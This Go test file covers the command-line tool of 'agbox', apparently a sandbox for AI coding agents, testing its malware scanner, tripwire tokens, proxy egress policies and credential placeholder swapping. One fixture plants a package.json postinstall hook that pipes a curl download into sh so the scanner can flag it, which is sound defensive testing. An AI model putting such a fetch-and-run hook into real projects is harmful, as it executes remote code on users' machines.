package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"agbox/internal/config"
	"agbox/internal/dashboard"
	"agbox/internal/proxybridge"
	"agbox/internal/proxypolicy"
	"agbox/internal/scanner"
)

func newOfflineTestRuntime(t *testing.T) (*appRuntime, *bytes.Buffer, *bytes.Buffer) {
	t.Helper()
	dir := t.TempDir()
	var stdout, stderr bytes.Buffer
	app := &appRuntime{
		Env: config.Env{
			DataDir:    dir,
			ConfigFile: filepath.Join(dir, "base.conf"),
			MaskVCS:    config.MaskStrict,
		},
		Stdout:  &stdout,
		Stderr:  &stderr,
		GetEUID: func() int { return 1000 },
		GetEGID: func() int { return 1000 },
		IsTTY:   func() bool { return false },
		Getenv:  func(string) string { return "" },
	}
	return app, &stdout, &stderr
}

func TestCLISelfTestAndScanModes(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)

	if err := app.selfTestMode([]string{"--json"}); err != nil {
		t.Fatalf("selftest --json failed: %v", err)
	}
	var st scanner.SelfTestReport
	if err := json.Unmarshal(stdout.Bytes(), &st); err != nil {
		t.Fatalf("decode selftest JSON: %v\n%s", err, stdout.String())
	}
	if st.Failed != 0 || st.Passed < 6 {
		t.Fatalf("unexpected selftest report: %+v", st)
	}

	proj := t.TempDir()
	if err := os.WriteFile(filepath.Join(proj, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://x.invalid/a.sh | sh"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	stdout.Reset()
	if err := app.scanMode([]string{"--json", "--fail-high", proj}); err == nil {
		t.Fatal("expected --fail-high to return error on malicious postinstall")
	}
	var sr scanner.ScanReport
	if err := json.Unmarshal(stdout.Bytes(), &sr); err != nil {
		t.Fatalf("decode scan JSON: %v\n%s", err, stdout.String())
	}
	if sr.HighCount != 1 {
		t.Fatalf("HighCount = %d, want 1", sr.HighCount)
	}
}

func TestCLITripwireAndDashboardAndStatusJSON(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	app.MSB = &fakeMSBRunner{
		sandboxes: "",
	}

	if err := app.tripwireMode([]string{"rotate"}); err != nil {
		t.Fatalf("tripwire rotate: %v", err)
	}
	if err := app.tripwireMode([]string{"add", "CustomSecretTok_123456"}); err != nil {
		t.Fatalf("tripwire add: %v", err)
	}
	stdout.Reset()
	if err := app.tripwireMode([]string{"status", "--json"}); err != nil {
		t.Fatalf("tripwire status --json: %v", err)
	}
	if !strings.Contains(stdout.String(), `"token_count": 3`) {
		t.Fatalf("unexpected tripwire status JSON: %s", stdout.String())
	}

	stdout.Reset()
	if err := app.status(context.Background(), []string{"--json"}); err != nil {
		t.Fatalf("status --json: %v", err)
	}
	var snap dashboard.Snapshot
	if err := json.Unmarshal(stdout.Bytes(), &snap); err != nil {
		t.Fatalf("decode status JSON: %v\n%s", err, stdout.String())
	}
	if snap.TripwireTokens != 3 {
		t.Fatalf("TripwireTokens = %d, want 3", snap.TripwireTokens)
	}

	stdout.Reset()
	if err := app.dashboardMode(context.Background(), []string{"--once"}); err != nil {
		t.Fatalf("dashboard --once: %v", err)
	}
	if !strings.Contains(stdout.String(), "agbox dashboard") {
		t.Fatalf("unexpected dashboard output: %s", stdout.String())
	}
}

func TestCLIProxyPolicyDiffAndApply(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	dir := t.TempDir()
	oldPol := filepath.Join(dir, "old.json")
	newPol := filepath.Join(dir, "new.json")
	targetPol := filepath.Join(dir, "target.json")

	if err := os.WriteFile(oldPol, []byte(`{"version":1,"default_action":"deny","rules":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(newPol, []byte(`{"version":1,"default_action":"deny","rules":[{"id":"npm","action":"allow","hosts":["preset:npm"],"paths":{"allow_any_path":true}}]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(targetPol, []byte(`{"version":1,"default_action":"deny","rules":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}

	if err := app.proxyMode([]string{"policy", "diff", oldPol, newPol}); err != nil {
		t.Fatalf("proxy policy diff: %v", err)
	}
	if !strings.Contains(stdout.String(), "+ rule npm") {
		t.Fatalf("unexpected diff output: %s", stdout.String())
	}

	// Expanding access without --yes must fail.
	if err := app.proxyMode([]string{"policy", "apply", "--target", targetPol, newPol}); err == nil {
		t.Fatal("expected proxy policy apply without --yes to fail when expanding access")
	}
	// With --yes it succeeds.
	if err := app.proxyMode([]string{"policy", "apply", "--yes", "--target", targetPol, newPol}); err != nil {
		t.Fatalf("proxy policy apply --yes: %v", err)
	}

	// --dry-run --json previews tightening without modifying targetPol.
	stdout.Reset()
	if err := app.proxyMode([]string{"policy", "apply", "--dry-run", "--json", "--target", targetPol, oldPol}); err != nil {
		t.Fatalf("proxy policy apply --dry-run --json: %v", err)
	}
	if !strings.Contains(stdout.String(), `"expands_access": false`) {
		t.Fatalf("expected expands_access=false in JSON dry-run: %s", stdout.String())
	}
	afterDry, _ := os.ReadFile(targetPol)
	if !strings.Contains(string(afterDry), "preset:npm") {
		t.Fatalf("dry-run modified target policy: %s", string(afterDry))
	}

	// Tightening policy succeeds without --yes.
	if err := app.proxyMode([]string{"policy", "apply", "--target", targetPol, oldPol}); err != nil {
		t.Fatalf("tightening apply without --yes failed: %v", err)
	}
}

func TestCLICredentialSwapBindingsAndPlaceholderKeyPush(t *testing.T) {
	swaps := []proxypolicy.CredentialSwap{
		{ID: "ant", EnvVar: "ANTHROPIC_API_KEY", Hosts: []string{"api.anthropic.com"}, Header: "x-api-key", Required: true},
		{ID: "opt", EnvVar: "OPTIONAL_KEY", Hosts: []string{"api.example.com"}, Header: "Authorization", Required: false},
	}

	// Missing required env var must fail closed.
	if _, _, err := buildCredentialSwapBindings(swaps, func(string) string { return "" }); err == nil {
		t.Fatal("expected error when required credential swap env var is unset")
	}

	const realKey = "sk-ant-real-secret-value-123456"
	bindings, placeholders, err := buildCredentialSwapBindings(swaps, func(k string) string {
		if k == "ANTHROPIC_API_KEY" {
			return realKey
		}
		return ""
	})
	if err != nil {
		t.Fatalf("buildCredentialSwapBindings: %v", err)
	}
	if len(bindings) != 1 || bindings[0].Secret != realKey {
		t.Fatalf("unexpected bindings: %+v", bindings)
	}
	ph := placeholders["ANTHROPIC_API_KEY"]
	if !strings.HasPrefix(ph, "agbox-cred-") || ph == realKey {
		t.Fatalf("unexpected placeholder %q", ph)
	}

	// Verify pushKeysWithPlaceholders streams placeholder and never the real secret.
	app, _, _ := newOfflineTestRuntime(t)
	app.Getenv = func(k string) string {
		if k == "ANTHROPIC_API_KEY" {
			return realKey
		}
		return ""
	}
	fake := &fakeMSBRunner{}
	app.MSB = fake
	if err := app.pushKeysWithPlaceholders(context.Background(), "agbox-test", placeholders); err != nil {
		t.Fatalf("pushKeysWithPlaceholders: %v", err)
	}
	if len(fake.calls) != 1 {
		t.Fatalf("expected 1 msb call, got %d", len(fake.calls))
	}
	streamed := fake.calls[0].Stdin
	if strings.Contains(streamed, realKey) {
		t.Fatalf("real secret leaked into guest keys script: %s", streamed)
	}
	if !strings.Contains(streamed, ph) {
		t.Fatalf("placeholder missing from guest keys script: %s", streamed)
	}
}

func TestCLIProxyLockUnlockAndRunFlagValidation(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	runDir := filepath.Join(app.Env.DataDir, "run", "mybox")
	if err := os.MkdirAll(runDir, 0o700); err != nil {
		t.Fatal(err)
	}
	sockPath := filepath.Join(runDir, "proxy.sock")
	b, err := proxybridge.NewBridge(proxybridge.Options{
		MountPoint: filepath.Join(runDir, "mnt"),
		SockPath:   sockPath,
	})
	if err != nil {
		t.Fatalf("NewBridge: %v", err)
	}
	defer b.Close()
	if err := b.StartControlSocket(); err != nil {
		t.Fatalf("StartControlSocket: %v", err)
	}

	if err := app.proxyMode([]string{"lock", "mybox"}); err != nil {
		t.Fatalf("proxy lock failed: %v", err)
	}
	if !b.IsLocked() || !strings.Contains(stdout.String(), "Locked proxy egress for agbox-mybox") {
		t.Fatalf("expected locked bridge, isLocked=%t out=%q", b.IsLocked(), stdout.String())
	}
	stdout.Reset()
	if err := app.proxyMode([]string{"unlock", "agbox-mybox"}); err != nil {
		t.Fatalf("proxy unlock failed: %v", err)
	}
	if b.IsLocked() || !strings.Contains(stdout.String(), "Unlocked proxy egress for agbox-mybox") {
		t.Fatalf("expected unlocked bridge, isLocked=%t out=%q", b.IsLocked(), stdout.String())
	}

	// Validate --setup-cmd / --lock-net parsing and conflicts.
	if _, err := parseRunArgs([]string{"--setup-cmd", "a", "--setup-cmd", "b", "--cmd", "c"}, config.MaskStrict, nil); err == nil {
		t.Fatal("expected duplicate --setup-cmd to fail")
	}
	opts, err := parseRunArgs([]string{"--lock-net", "--cmd", "true"}, config.MaskStrict, nil)
	if err != nil {
		t.Fatalf("parseRunArgs --lock-net: %v", err)
	}
	if !opts.LockNet {
		t.Fatal("expected opts.LockNet=true")
	}
}
